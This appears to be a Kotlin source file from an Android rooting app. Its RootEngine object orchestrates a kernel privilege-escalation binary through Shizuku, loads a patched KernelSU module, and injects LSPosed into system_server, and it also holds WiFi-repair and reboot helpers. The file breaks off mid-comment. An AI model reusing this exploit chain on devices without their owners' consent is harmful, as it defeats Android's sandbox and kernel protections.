package com.sunday.hanroot

import android.content.Context
import android.util.Log
import rikka.shizuku.Shizuku
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader

/**
 * RootEngine — 通过 Shizuku (adb shell, uid 2000) 执行 native 工具，完成整套提权+加载流程。
 *
 * 关键事实（来自本项目实测）：
 *  - 提权 exploit 必须在 adb shell / Shizuku 的 uid 2000 上下文运行：
 *    App 沙箱内 io_uring_setup 被 seccomp 拦截，且读不到 /proc/slabinfo。
 *  - ko 的加载/符号重定位都在拿到 root 之后进行。
 *  - 流程：等待负载回落 -> pwn_stage 提权 -> dump kallsyms -> ko_patch -> insmod -> 授权。
 */
object RootEngine {

    private const val TAG = "RootEngine"
    private const val DEV = "/data/local/tmp"

    /** 内核真实异常特征。刻意排除 payload 自身打印的 panic_on_warn/panic_on_oops 文本。 */
    private val regexKernelFault = Regex(
        "(?i)(kernel\\s+panic|oops:|fatal\\s+exception|AP_S_PANIC|" +
            "sys\\.resettype=abnormal|unable\\s+to\\s+handle\\s+kernel\\s+NULL\\s+pointer)"
    )

    /**
     * 日志汇聚：由 MainActivity 注入 appendLog，把所有底层命令执行细节写进日志页，
     * 方便测试新功能时一键抓取完整信息。为 null 时不记录。
     */
    var logSink: ((String) -> Unit)? = null
    private fun logExec(cmd: String, r: ExecResult, channel: String = "shizuku") {
        if (logSink == null) return
        val out = (r.stdout + if (r.stderr.isNotBlank()) "\n[stderr] " + r.stderr else "").trim()
        val clipped = if (out.length > 800) out.take(800) + " …(已截断 ${out.length} 字符)" else out
        runCatching {
            logSink?.invoke("CMD[$channel] exit=${r.exitCode} $cmd" +
                if (clipped.isNotEmpty()) "  → $clipped" else "")
        }
    }

    // assets/bin 下的二进制会被 releaseAssets() 放到 /data/local/tmp 并 chmod 755
    private const val PWN = "$DEV/pwn_stage"
    private const val PWN_180 = "$DEV/pwn_stage_180"
    private const val VERMAGIC_194 = "5.15.194-android13-8-gd1cdcc28f0f7 SMP preempt mod_unload modversions aarch64"
    private const val VERMAGIC_180 = "5.15.180-android13-8-g1c54d617912d SMP preempt mod_unload modversions aarch64"
    private const val PAYLOAD = "$DEV/root_payload"
    private const val KO_PATCH = "$DEV/ko_patch"
    private const val KSU_KO = "$DEV/ksu-magic5-35257-uapi6.ko"
    private const val KSU_FINAL = "$DEV/ksu_final.ko"
    private const val KS = "$DEV/ks_live.txt"

    // 电源菜单软重启会杀掉 App 进程，无法在重启后直接跑网络恢复。
    // 软重启前用 root 埋这个标记，App 下次进入主页时消费它并恢复网络栈。
    private const val NET_RESET_FLAG = "$DEV/han_need_netreset"

    /** 设备是否满足 Shizuku 执行条件 */
    fun shizukuAvailable(): Boolean = try {
        Shizuku.pingBinder() && Shizuku.checkSelfPermission() == android.content.pm.PackageManager.PERMISSION_GRANTED
    } catch (e: Throwable) {
        Log.w(TAG, "shizuku not available", e)
        false
    }

    /**
     * 本次开机的唯一标识。完整重启会变化，软重启（userspace reboot）保持不变。
     * 用它判断 root/LSPosed 完成态是否仍属于同一次开机，避免仅靠 uptime/elapsedRealtime
     * 在完整重启后再次满足阈值而误报“已 Root”。
     */
    fun bootId(): String? = runCatching {
        File("/proc/sys/kernel/random/boot_id").readText().trim().ifEmpty { null }
    }.getOrDefault(null)

    /** 检查当前是否已取得 root；优先 14444 root shell，其次 Shizuku，最后 App 直接 su */
    fun isRooted(): Boolean {
        val viaSocket = runCatching {
            execRootSocket("id", 5_000).stdout.contains("uid=0(root)")
        }.getOrDefault(false)
        if (viaSocket) return true
        val viaShizuku = runCatching {
            val r = exec("su -c id", timeoutMs = 8_000)
            r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
        }.getOrDefault(false)
        if (viaShizuku) return true
        return runCatching {
            val r = execLocalRoot("id", 12_000)
            r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
        }.getOrDefault(false)
    }

    /**
     * 关机 / 重启。
     * 【坑】旧实现只用 Shizuku 的 uid 2000 shell 执行 `reboot`，部分机型 shell 没有
     * CAP_SYS_BOOT 或 setprop sys.powerctl 被 SELinux 拒绝，命令失败但 Result 被吞掉，
     * 用户看到的就是「点确认没反应」。现在优先走 root(su)，逐级回退到普通 shell。
     * 命令一旦生效设备立刻重启/关机、进程会被断开，因此「无明确权限错误」即视为已下发。
     */
    fun powerOff(): Result<Unit> = runCatching { issuePower("-p", "shutdown") }

    /** 完整重启，会丢失临时 Root */
    fun restart(): Result<Unit> = runCatching { issuePower("", "reboot") }

    /**
     * 软重启（userspace reboot）：保留临时 Root，走真机验证过的 ksud soft-reboot 路径。
     * 不能只依赖 Shizuku 的 su：关闭 Shell 授权后 Shizuku su 会失败，但 14444 root socket
     * 仍然可用（SukiSU Nova 自己的软重启也是直接走 root，不经过 Shell）。
     */
    fun softReboot(): Result<Unit> = runCatching {
        // 软重启只重建 framework，wpa_supplicant / WiFi HAL / Telephony 数据链路不重启，
        // 会导致 WiFi 掉线、部分 app 断网、VPN 失效。App 进程会被软重启杀掉，无法自己
        // 恢复，所以先埋一个磁盘标记，下次进入主页时消费标记并重置网络栈。
        // 用 execRoot（socket/su）而非普通 shell，确保标记能写入 /data/local/tmp。
        runCatching { execRoot("echo 1 > $NET_RESET_FLAG", 8_000) }

        // 【坑 2026-12-20】ksud 必须在 ksu 的 su context 下执行，不能用 14444 socket。
        // socket 是 u:r:ueventd:s0，ksud 在其中会静默失败；而 execRootSocket 把退出码
        // 恒写成 0，于是日志显示 "CMD[socket]:14444 exit=0 ksud soft-reboot" 看似成功，
        // 设备却纹丝不动 —— 用户连点 3 次没反应就是这么来的。
        // 改用 execSu（Shizuku su → 本地 su），与 fixLsposed 里真机验证过的路径一致。
        val ksud = "/data/adb/ksu/bin/ksud"

        // 先确认 su 通道真的能拿到 root，避免把"su 不可用"误判成软重启成功。
        // 这一步必须成功，否则明确失败并引导用户授权，而不是静默假成功。
        val probe = runCatching { execSu("id", 8_000) }.getOrNull()
            ?: throw IllegalStateException("无可用 Root 通道：请先在管理器给 Shell 授权 Root")
        val probeText = probe.stdout + probe.stderr
        if (!probeText.contains("uid=0(root)")) {
            runCatching { execRoot("rm -f $NET_RESET_FLAG", 8_000) }
            throw IllegalStateException("无可用 Root 通道：请先在管理器给 Shell 授权 Root")
        }

        // 下发软重启。命令一旦生效会立刻掐断 shell —— 此时 execSu 抛错属正常，
        // 视为已下发；返回但输出里没有明确拒绝字样，同样视为已下发。
        val su = runCatching { execSu("$ksud soft-reboot", 10_000) }.getOrNull()
        if (su == null) return@runCatching Unit
        val text = (su.stdout + su.stderr).trim()
        if (!execDenied(su) && !text.contains("No such file", ignoreCase = true) &&
            !text.contains("not found", ignoreCase = true) &&
            !text.contains("inaccessible", ignoreCase = true)) {
            return@runCatching Unit
        }

        // su 通道报了明确权限/路径错误：清掉标记，如实告知用户
        runCatching { execRoot("rm -f $NET_RESET_FLAG", 8_000) }
        throw IllegalStateException(text.ifBlank { "未找到 ksud，无法软重启" })
    }

    /**
     * 消费"软重启后需重置网络"标记。返回 true 表示本次确属软重启后首次进入。
     * 注意：只删标记，不在这里延时——软重启后 framework 反复重建，App 进程随时被杀，
     * 依赖 App 存活的延时线程从来走不完（实测 9 次消费标记却 0 次 svc 命令）。
     */
    fun consumeNetResetFlag(): Boolean {
        val r = runCatching { execRoot("if [ -f $NET_RESET_FLAG ]; then rm -f $NET_RESET_FLAG; echo PENDING; fi", 8_000) }
            .getOrNull() ?: return false
        return (r.stdout + r.stderr).contains("PENDING", ignoreCase = true)
    }

    /**
     * 把网络恢复安排成一个脱离 App 进程的 root 后台脚本。
     * 软重启后 App 会被反复杀死，任何跑在 App 线程里的延时都不可靠；这里通过
     * 14444 root socket 提交一个 setsid 脚本，脚本自己 sleep 等 framework 稳定后执行
     * svc 重置，完全不依赖 App 存活。脚本执行结果写入标记文件供日志核对。
     */
    fun scheduleNetworkRestore(): Boolean {
        val resultFlag = "$DEV/han_netreset_result"
        // 【坑 2026-12-20 根因纠错】旧版 svc wifi disable + 飞行模式切换会令 QCA6490
        // 走 PCIe 断电，2~3 秒后 enable 撞进半关状态→MHI 固件加载超时(-110)→芯片卡死。
        // 改为温和重连：只 ip link up + cmd wifi reconnect + 轮询真实 IP，绝不主动关 WiFi。
        val script = "setsid sh -c '" +
                "echo SCHEDULED > $resultFlag; " +
                "sleep 10; " +
                "echo RUNNING > $resultFlag; " +
                "svc data disable 2>&1; " +
                "sleep 1; " +
                "svc data enable 2>&1; " +
                "ip link set wlan0 up >/dev/null 2>&1; " +
                "WIFI_ON=\$(settings get global wifi_on 2>/dev/null); " +
                "[ \"\$WIFI_ON\" != \"1\" ] && svc wifi enable >/dev/null 2>&1; " +
                "SUP=\$(getprop init.svc.wpa_supplicant 2>/dev/null); " +
                "[ \"\$SUP\" = \"stopped\" ] && setprop ctl.start wpa_supplicant >/dev/null 2>&1; " +
                "cmd wifi reconnect >/dev/null 2>&1; " +
                "i=0; " +
                "while [ \$i -lt 20 ]; do " +
                "WIP=\$(ip addr show wlan0 2>/dev/null | grep -o \"inet [0-9.]*\" | head -n1); " +
                "[ -n \"\$WIP\" ] && break; " +
                "if [ \$((i % 5)) -eq 0 ] && [ \$i -gt 0 ]; then cmd wifi reconnect >/dev/null 2>&1; fi; " +
                "i=\$((i+1)); " +
                "sleep 1; " +
                "done; " +
                "WIP=\$(ip addr show wlan0 2>/dev/null | grep -o \"inet [0-9.]*\" | head -n1); " +
                "echo WIFI_ON=\$(settings get global wifi_on) IP=\$WIP > $resultFlag" +
                "' >/dev/null 2>&1 < /dev/null &"
        val r = runCatching { execRootSocket(script, 8_000) }.getOrNull() ?: return false
        return !execDenied(r)
    }

    /**
     * 修复刷入第三方 KSU 模块后 WiFi 连不上：framework 认为 WiFi 已开，
     * 但 wlan0 停在 NO-CARRIER/DORMANT，wpa_supplicant 状态机与 HAL 不同步。
     *
     * 【2026-12-20 根因纠错】绝不能先 svc wifi disable 再 enable：
     * QCA6490 有独立于 framework 的空闲省电定时器(hdd_psoc_idle_timeout_callback)，
     * disable 令 vdev 销毁→芯片进 idle→psoc shutdown→hif_pci_disable_bus(PCIe 物理断电)，
     * 2~3 秒后的 enable 撞进半关不关的中间态(Modules not enabled, Present status:2)，
     * 随后 MHI 上电超时/fallback firmware -110，芯片卡死在 Firmware Download Error→DISABLE。
     * 因此改为：先探测 wlan0 已有 IP 就直接返回；没有 IP 只做温和重连
     * (ip link up + cmd wifi reconnect)，不碰 svc wifi disable/enable 开关。
     *
     * 必须走 su context：14444 socket 的 ueventd context 跑不了 svc/am/settings。
     * 刷入模块后临时 payload 已随重启消失，本就只能靠 su，故直接走 su 通道。
     */
    fun repairWifi(): Result<String> = runCatching {
        val script = """
            echo BEFORE_WIFI_ON=${'$'}(settings get global wifi_on 2>/dev/null)
            echo BEFORE_WLAN0=${'$'}(ip link show wlan0 2>/dev/null | head -n1)
            echo BEFORE_WLAN0_IP=${'$'}(ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1)
            # 0) wlan0 已经有 IP 就无需任何复位，直接成功返回（避免制造不必要的上下电）
            CUR_IP=${'$'}(ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1)
            if [ -n "${'$'}CUR_IP" ]; then
              echo ALREADY_CONNECTED=1
              echo AFTER_WIFI_ON=${'$'}(settings get global wifi_on 2>/dev/null)
              echo AFTER_WLAN0=${'$'}(ip link show wlan0 2>/dev/null | head -n1)
              echo AFTER_WLAN0_IP=${'$'}CUR_IP
              echo WIFI_REPAIR_DONE
              exit 0
            fi
            # 1) 温和重连：只把网卡拉 up + 主动重连，绝不 svc wifi disable/enable
            #    （开关=1 但无 IP 时 framework 已经认为 WiFi 开着，不需要再切开关）
            ip link set wlan0 up >/dev/null 2>&1
            WIFI_ON=${'$'}(settings get global wifi_on 2>/dev/null)
            if [ "${'$'}WIFI_ON" != "1" ]; then
              # 仅当开关确实是关的，才 enable 一次（这是正常上电，不涉及竞态）
              svc wifi enable >/dev/null 2>&1
              sleep 3
            fi
            cmd wifi reconnect >/dev/null 2>&1
            # supplicant 若已死则温和拉起一次（ctl.start 而非先 stop）
            SUP=${'$'}(getprop init.svc.wpa_supplicant 2>/dev/null)
            [ "${'$'}SUP" = "stopped" ] && setprop ctl.start wpa_supplicant >/dev/null 2>&1
            # 2) 轮询最多 20 秒等 wlan0 真正拿到 IP，而不是只看开关
            i=0
            while [ ${'$'}i -lt 20 ]; do
              WIP=${'$'}(ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1)
              [ -n "${'$'}WIP" ] && break
              # 每 5 秒补一次 reconnect，帮 framework 重关联已保存网络
              if [ ${'$'}((i % 5)) -eq 0 ] && [ ${'$'}i -gt 0 ]; then cmd wifi reconnect >/dev/null 2>&1; fi
              i=${'$'}((i+1))
              sleep 1
            done
            echo AFTER_WIFI_ON=${'$'}(settings get global wifi_on 2>/dev/null)
            echo AFTER_WLAN0=${'$'}(ip link show wlan0 2>/dev/null | head -n1)
            echo AFTER_WLAN0_IP=${'$'}(ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1)
            echo AFTER_SUPPLICANT=${'$'}(dumpsys wifi 2>/dev/null | grep -i 'mSupplicantState' | head -n1 | tr -d '\n')
            echo WIFI_REPAIR_DONE
        """.trimIndent()
        // 【坑】App 进程 PATH 里没有 su，必须优先走 Shizuku shell 里的 su；
        // execSu 内部再回退到本地绝对路径 su，避免直接 ProcessBuilder("su") 报 error=2。
        val r = runCatching { execSu(script, 75_000) }
            .getOrElse { e -> throw IllegalStateException("无可用 Root 通道：${e.message ?: "未知错误"}") }
        val out = (r.stdout + r.stderr).trim()
        if (execDenied(r)) {
            throw IllegalStateException("无可用 Root 通道：请先在管理器给 Shell 授权 Root")
        }
        if (!out.contains("WIFI_REPAIR_DONE")) {
            throw IllegalStateException("修复脚本未完成：$out")
        }
        // 【关键】开关打开 ≠ 连上网。必须校验 wlan0 真的拿到 IP，否则如实报失败，
        // 不再无条件弹「网络已重建」误导用户。
        val ip = out.lineSequence()
            .firstOrNull { it.startsWith("AFTER_WLAN0_IP=") }
            ?.removePrefix("AFTER_WLAN0_IP=")
            ?.trim()
        if (ip.isNullOrEmpty()) {
            // 【2026-12-20】区分两种失败，不再笼统提示「重新选择网络」：
            // 命中固件崩溃特征说明芯片已死，framework 层重试无意义。
            if (wifiFirmwareCrashed()) {
                // 实验性兜底：尝试 CNSS2 SSR 单独复位 WiFi 子系统（避免整机重启）
                val ssrDone = tryCnssSsrReset()
                Thread.sleep(6_000) // 等子系统重新 probe + 重新加载固件
                val again = runCatching {
                    execRoot("ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1", 8_000)
                }.getOrNull()?.let { (it.stdout + it.stderr).trim() }
                if (!again.isNullOrEmpty()) {
                    return@runCatching out + "\nCNSS_SSR=1 WIFI_RECOVERED=1 AFTER_WLAN0_IP=$again"
                }
                throw IllegalStateException(
                    "WiFi 芯片固件已崩溃（MHI/Firmware Error）${if (ssrDone) "，已尝试子系统复位仍未恢复" else ""}。" +
                            "请完整重启手机（必须断电重启，不是软重启）让 WiFi 芯片彻底复位；" +
                            "若反复出现，建议卸载最近刷入的第三方 KSU 模块。"
                )
            }
            throw IllegalStateException("WiFi 已开启但未获取到 IP，请在系统设置里重新选择网络")
        }
        out
    }

    /**
     * 检测 dmesg 是否出现 WiFi 芯片固件崩溃特征（QCA6490 / CNSS2）。
     * 命中说明芯片卡在 Firmware Download Error → DISABLE，framework 层任何
     * disable/enable/reconnect 都救不回来，只有让芯片彻底断电复位才可能恢复。
     */
    private fun wifiFirmwareCrashed(): Boolean {
        val r = runCatching {
            execRoot(
                "dmesg | grep -iE 'MHI power up returns timeout|Firmware Download Error|" +
                        "fallback firmware.*-110|cnss: fatal|Modules not enabled' | tail -20",
                10_000
            )
        }.getOrNull() ?: return false
        if (execDenied(r)) return false
        val text = r.stdout + r.stderr
        return text.contains("MHI power up returns timeout", true) ||
                text.contains("Firmware Download Error", true) ||
                text.contains("cnss: fatal", true) ||
                (text.contains("fallback firmware", true) && text.contains("-110"))
    }

    /**
     * 实验性：通过 CNSS2 的 shutdown 节点尝试单独复位 WiFi 子系统（SSR），
     * 避免整机重启。仅在固件崩溃且节点可写时尝试一次；失败不阻断，返回 false。
     * 注意：不同内核节点路径可能不同，找不到就放弃；写节点可能影响调试/触发 ramdump，
     * 故只作为兜底，优先级低于「如实提示完整重启」。
     */
    private fun tryCnssSsrReset(): Boolean {
        val node = "/sys/devices/platform/soc/b0000000.qcom,cnss-qca-converged/shutdown"
        val cmd = "[ -w $node ] && echo 1 > $node && echo CNSS_SSR_TRIGGERED || echo CNSS_SSR_UNAVAILABLE"
        val r = runCatching { execRoot(cmd, 10_000) }.getOrNull() ?: return false
        if (execDenied(r)) return false
        return (r.stdout + r.stderr).contains("CNSS_SSR_TRIGGERED")
    }

    private fun issuePower(flag: String, powerctl: String) {
        val rebootCmd = "reboot$flag".trim()
        var lastError = ""

        // 先走 root 通道：14444 socket → 本地 su → Shizuku su（关闭 Shell 授权时 socket 仍可用）
        val rootCandidates = listOf(
            "/system/bin/setprop sys.powerctl $powerctl",
            "/system/bin/$rebootCmd"
        )
        for (cmd in rootCandidates) {
            val r = runCatching { execRoot(cmd, 10_000) }.getOrNull() ?: continue
            val text = (r.stdout + r.stderr).trim()
            if (!execDenied(r)) return
            lastError = text
        }

        // 最后用普通 shell 兜底
        val shellCandidates = listOf(
            "setprop sys.powerctl $powerctl",
            rebootCmd
        )
        for (cmd in shellCandidates) {
            val r = runCatching { exec(cmd, 10_000) }.getOrNull() ?: continue
            val text = (r.stdout + r.stderr).trim()
            if (!execDenied(r)) return
            lastError = text
        }
        throw IllegalStateException(lastError.ifBlank { "所有重启方式均失败" })
    }

    /**
     * 已 Root 时直接通过 root 通道拉起指定包名的 Launcher Activity。
     * 用于绕过 Android 11+ 包可见性限制（getLaunchIntentForPackage 返回 null）。
     */
    fun launchAppAsRoot(pkg: String): Boolean {
        val resolve = runCatching {
            execRoot("cmd package resolve-activity --brief $pkg", timeoutMs = 8_000)
        }.getOrNull()
        val component = ((resolve?.stdout ?: "") + (resolve?.stderr ?: ""))
            .lines()
            .map { it.trim() }
            .lastOrNull { it.contains("/") && !it.startsWith("priority=") }
        if (!component.isNullOrBlank()) {
            val r = runCatching {
                execRoot("cmd activity start-activity --user 0 -n $component", timeoutMs = 10_000)
            }.getOrNull()
            if (r != null && !execDenied(r)) return true
        }
        // 兜底：monkey 直接按包名启动
        val monkey = runCatching {
            execRoot("monkey -p $pkg -c android.intent.category.LAUNCHER 1", timeoutMs = 10_000)
        }.getOrNull() ?: return false
        val out = monkey.stdout + monkey.stderr
        return !execDenied(monkey) &&
            !out.contains("No activities found", ignoreCase = true) &&
            !out.contains("monkey aborted", ignoreCase = true)
    }

    /**
     * 强制走 Shizuku 的 `su -c` 执行命令。
     * 【坑】14444 root socket 的 context 是 u:r:ueventd:s0，PATH 里没有 /data/adb/ksu/bin，
     * 执行 lspctl/ksud/znctl 会 "inaccessible or not found" 或空输出；而这些 LSP 相关命令
     * 必须在 ksu 的 su context 下才能跑。凡涉及 lspctl/ksud/znctl/daemon/zygote 都用本方法。
     */
    private fun execSu(cmd: String, timeoutMs: Int = 8_000): ExecResult {
        val quoted = cmd.replace("'", "'\\''")
        val viaShizuku = runCatching { exec("su -c '$quoted'", timeoutMs) }.getOrNull()
        if (viaShizuku != null && (viaShizuku.stdout + viaShizuku.stderr).isNotBlank()) return viaShizuku
        return execLocalRoot(cmd, timeoutMs)
    }

    /** 检测 LSPosed 是否已成功运行（lspd 在线且 system_server 已注入）。
     *  必须以 lspctl 的 `System server: connected` 为准：socket 的 ueventd context 跑不了
     *  lspctl（报 "Android runtime environment is unavailable; use su instead of tsu"），
     *  因此这里走 su 通道；Shizuku 未授权时返回 false，由 UI 提示先授权 Shizuku。 */
    fun lsposedActive(): Boolean = runCatching {
        val cmd = """
            LSPCTL=""
            for p in /data/adb/ksu/bin/lspctl /data/adb/modules/zygisk_lsposed/bin/lspctl; do
              [ -x "${'$'}p" ] && LSPCTL="${'$'}p" && break
            done
            [ -z "${'$'}LSPCTL" ] && LSPCTL="lspctl"
            "${'$'}LSPCTL" status 2>/dev/null
        """.trimIndent()
        val r = execSu(cmd, timeoutMs = 8_000)
        (r.stdout + r.stderr).contains("System server: connected", ignoreCase = true)
    }.getOrDefault(false)

    enum class SuState { OK, NO_ROOT, DENIED, UNKNOWN }

    /** 不依赖 root 判断临时 KernelSU 模块是否仍加载（关闭 Shell 授权后 su 会隐藏，但模块还在） */
    fun isKernelRootLoaded(): Boolean = runCatching {
        val modules = File("/proc/modules").let { if (it.canRead()) it.readText() else "" }
        modules.contains("kernelsu", ignoreCase = true) ||
            File("/sys/module/kernelsu").exists()
    }.getOrDefault(false)

    /**
     * 区分 Shizuku 的 su 失败原因：
     * - NO_ROOT：su 不可用，且内核里确实没有临时 Root 模块；
     * - DENIED：su 不可用，但 KernelSU 模块仍在（Shell 授权被关闭时 su 会报 inaccessible/not found）；
     * - UNKNOWN：其他错误。
     */
    fun shellSuState(): SuState {
        val r = runCatching { exec("su -c id", timeoutMs = 8_000) }.getOrNull() ?: return SuState.UNKNOWN
        val out = (r.stdout + r.stderr).trim()
        if (r.exitCode == 0 && out.contains("uid=0(root)")) return SuState.OK
        val lower = out.lowercase()
        return when {
            lower.contains("inaccessible") || lower.contains("not found") ||
                lower.contains("no such file") ->
                if (isKernelRootLoaded()) SuState.DENIED else SuState.NO_ROOT
            lower.contains("denied") || lower.contains("not allowed") ||
                lower.contains("rejected") || lower.contains("permission") -> SuState.DENIED
            else -> if (isKernelRootLoaded()) SuState.DENIED else SuState.UNKNOWN
        }
    }

    /** 修复 LSPosed 专用：仅通过 Shizuku 的 su 判定是否已获 KernelSU 授权 */
    fun isRootedViaSu(): Boolean = shellSuState() == SuState.OK

    /**
     * 修复临时 Root 下 LSPosed 未生效。
     *
     * 完整成功路径（2026-12-19 08:49 真机逐步坐实）：
     * - 关闭内置 Zygisk(NyaZygisk)，改由独立 ZygiskNext(zygisksu) 接管注入。
     * - 若注入链坏（znctl 报 Last injection failed / failed to connect / inject_state≠1），
     *   先 `ksud soft-reboot` 重建 → znctl 恢复 zygote_states:2 / inject_state:1。
     * - 手动拉起 LSPosed daemon（走 Shizuku su，不能用 14444 socket）：
     *   `setsid /data/adb/modules/zygisk_lsposed/daemon --force` → lspctl 可读但 not connected。
     * - `setprop ctl.restart zygote` 软重启 zygote → System server: connected，ko 不丢、Root 保留。
     *
     * 致命教训（2026-12-18~19 真机验证）：
     * - 【必须】先关内置 Zygisk。内置 NyaZygisk enabled 时，手动 lspd 与 zygote 重启
     *   都会触发完整内核 panic（sys.resettype=abnormal:AP_S_PANIC、ro.boot.init_fatal_panic=true），
     *   临时 ko 随之丢失。关掉内置、只用独立 zygisksu 后，soft-reboot 与 zygote 重启均不丢 Root。
     * - 绝不执行 `ksud zygisk on`（那会重新打开内置 Zygisk，回到 panic 路径）。
     * - daemon 与 zygote 重启命令必须走 Shizuku su 通道：execRoot 的 14444 socket 在后台
     *   setsid / framework 重启时会因输出流继承或连接断开而失败。
     * - daemon wrapper 会 segfault 但 lspd 能起；以 `lspctl status` 能读出版本为准，
     *   注入成功以 `System server: connected` 为准。
     *
     * 返回状态前缀：OK / NEED_REBOOT（注入未恢复）
     */
    fun fixLsposed(): Result<String> = runCatching {
        val KSUD = "/data/adb/ksu/bin/ksud"
        val LSPCTL = "/data/adb/ksu/bin/lspctl"
        val ZNCTL = "/data/adb/ksu/bin/znctl"
        val DAEMON = "/data/adb/modules/zygisk_lsposed/daemon"

        // 本次流程是否发生过软重启（ksud soft-reboot / zygote restart）。
        // 凡是软重启过的，成功后都要重置 WiFi 栈，否则 WifiService 与 wpa_supplicant
        // 状态机不同步，WiFi 开关会点了没反应/自动弹回（移动数据正常）。
        var frameworkRestarted = false
        fun okWithWifi(): String {
            // LSP 修复后的自动重置仍保留移动数据（M5p 反馈过流量也断），并启用深度 WiFi 重置
            if (frameworkRestarted) {
                runCatching { resetNetworkStack(includeMobileData = true, deepWifi = true) }
            }
            return "OK"
        }

        // 0) 基础校验：ksud 与 LSPosed daemon 必须在（全部走 su，socket 的 ueventd context 跑不了这些）
        val kchk = execSu("[ -x $KSUD ] && echo HAS_KSUD || echo NO_KSUD", timeoutMs = 8_000)
        if (!(kchk.stdout + kchk.stderr).contains("HAS_KSUD")) {
            throw IllegalStateException("未找到 ksud")
        }
        val mchk = execSu("[ -x $DAEMON ] && echo HAS_LSP || echo NO_LSP", timeoutMs = 8_000)
        if (!(mchk.stdout + mchk.stderr).contains("HAS_LSP")) {
            throw IllegalStateException("未找到 LSPosed 模块")
        }

        // 1) 若已注入直接返回成功
        val before = execSu("$LSPCTL status 2>&1", timeoutMs = 8_000)
        if ((before.stdout + before.stderr).contains("System server: connected", ignoreCase = true)) {
            return@runCatching okWithWifi()
        }

        // 2) 【关键】关闭内置 Zygisk，避免与独立 zygisksu 冲突并在 zygote 重启时 panic。
        //    仅当 status 明确 enabled:true 时执行，命令幂等。
        val zst = execSu("$KSUD zygisk status 2>&1", timeoutMs = 8_000)
        val zstText = zst.stdout + zst.stderr
        if (zstText.contains("\"enabled\":true", ignoreCase = true)) {
            execSu("$KSUD zygisk off >/dev/null 2>&1", timeoutMs = 20_000)
        }

        // 3) 确认独立 ZygiskNext 注入链已就绪（zygote 已注入 + 识别到 lsposed 模块）。
        //    坏链有两种表现：①zygote_states:0 / inject_state≠1；②`Last injection failed!`
        //    或 `failed to connect to server`（daemon 没连上、状态读不到）。两种都要重建。
        //    实测（12-19 08:48）：内置 Zygisk 关闭时 `ksud soft-reboot` 不丢 ko，
        //    且能把注入链恢复成 zygote_states:2 / inject_state:1。
        val zn = execSu("$ZNCTL status 2>&1", timeoutMs = 8_000)
        val znText = zn.stdout + zn.stderr
        val znExited = znText.contains("User requested to exit", ignoreCase = true) ||
                znText.contains("failed to connect", ignoreCase = true) ||
                znText.contains("not running", ignoreCase = true)
        val chainBroken = znText.contains("inject_state:1", ignoreCase = true).not() ||
                znText.contains("zygote_states:0", ignoreCase = true) ||
                znText.contains("Last injection failed", ignoreCase = true) ||
                znExited
        if (chainBroken) {
            var ready = false
            // Zygisk Next 界面显示 "User requested to exit!" 时 zygiskd 已退出。
            // 先手动拉起 daemon，避免每次都要走 soft-reboot（有些环境 soft-reboot 不会重新拉起它）。
            if (znExited) {
                val startZn = "cd /data/adb/modules/zygisksu && " +
                        "setsid ./bin/zygiskd daemon >/data/adb/zygisksu_daemon.log 2>&1 < /dev/null &"
                val quotedStart = startZn.replace("'", "'\\''")
                runCatching { exec("su -c '$quotedStart'", timeoutMs = 8_000) }
                for (i in 0 until 12) {
                    Thread.sleep(500)
                    val st = execSu("$ZNCTL status 2>&1", timeoutMs = 8_000)
                    val t = st.stdout + st.stderr
                    if (t.contains("inject_state:1", ignoreCase = true) &&
                        !t.contains("zygote_states:0", ignoreCase = true) &&
                        !t.contains("Last injection failed", ignoreCase = true) &&
                        !t.contains("User requested to exit", ignoreCase = true)) {
                        ready = true
                        break
                    }
                }
            }
            if (!ready) {
                frameworkRestarted = true
                try {
                    execSu("$KSUD soft-reboot >/dev/null 2>&1", timeoutMs = 10_000)
                } catch (_: Throwable) {
                }
                // 软重启会让 framework 短暂离线，等待注入链恢复（最多 90s）。
                for (i in 0 until 90) {
                    Thread.sleep(1000)
                    val st = execSu("$ZNCTL status 2>&1", timeoutMs = 8_000)
                    val t = st.stdout + st.stderr
                    if (t.contains("inject_state:1", ignoreCase = true) &&
                            !t.contains("zygote_states:0", ignoreCase = true) &&
                            !t.contains("Last injection failed", ignoreCase = true)) {
                        ready = true
                        break
                    }
                }
            }
            if (!ready) throw IllegalStateException("Zygisk 注入链重建失败")
        }

        // 4) 手动拉起 LSPosed daemon（成功路径的关键一步）。
        //    【坑】execRoot 走 14444 socket，后台 setsid 子进程继承 socket 流导致阻塞/失败；
        //    必须走 Shizuku 的 `su -c` 通道。daemon wrapper 会 segfault，但只要 lspd 进程
        //    起来、lspctl 能读出版本即视为成功（真机 08:49 验证）。
        val quoted = "setsid $DAEMON --force >/data/local/tmp/han_lspd.log 2>&1 < /dev/null &".replace("'", "'\\''")
        runCatching { exec("su -c '$quoted'", timeoutMs = 8_000) }
        var daemonOnline = false
        for (i in 0 until 20) {
            Thread.sleep(500)
            val st = execSu("$LSPCTL status 2>&1", timeoutMs = 8_000)
            val s = st.stdout + st.stderr
            if (s.contains("LSPosed", ignoreCase = true) &&
                    !s.contains("cannot connect", ignoreCase = true)) {
                daemonOnline = true
                break
            }
        }
        if (!daemonOnline) throw IllegalStateException("LSPosed daemon 启动失败")

        // 5) daemon 起来后再软重启 zygote，让 liblspd.so 注入 system_server。
        //    内置 Zygisk 已关闭，实测此步不丢 ko。
        val afterDaemon = execSu("$LSPCTL status 2>&1", timeoutMs = 8_000)
        if ((afterDaemon.stdout + afterDaemon.stderr).contains("System server: connected", ignoreCase = true)) {
            return@runCatching okWithWifi()
        }
        //    同样走 Shizuku su 通道；zygote 重启瞬间 socket/adb 会断，需容错。
        frameworkRestarted = true
        runCatching { exec("su -c 'setprop ctl.restart zygote'", timeoutMs = 5_000) }

        // 6) 等待 zygote/system_server 重新起来后复检（重启期间连接会断，需容错）
        for (i in 0 until 60) {
            Thread.sleep(1000)
            val st = execSu("$LSPCTL status 2>&1", timeoutMs = 8_000)
            val s = st.stdout + st.stderr
            if (s.contains("System server: connected", ignoreCase = true)) {
                return@runCatching okWithWifi()
            }
        }
        // 复检仍未连接：注入链未恢复，App 内无解
        "NEED_REBOOT"
    }

    /**
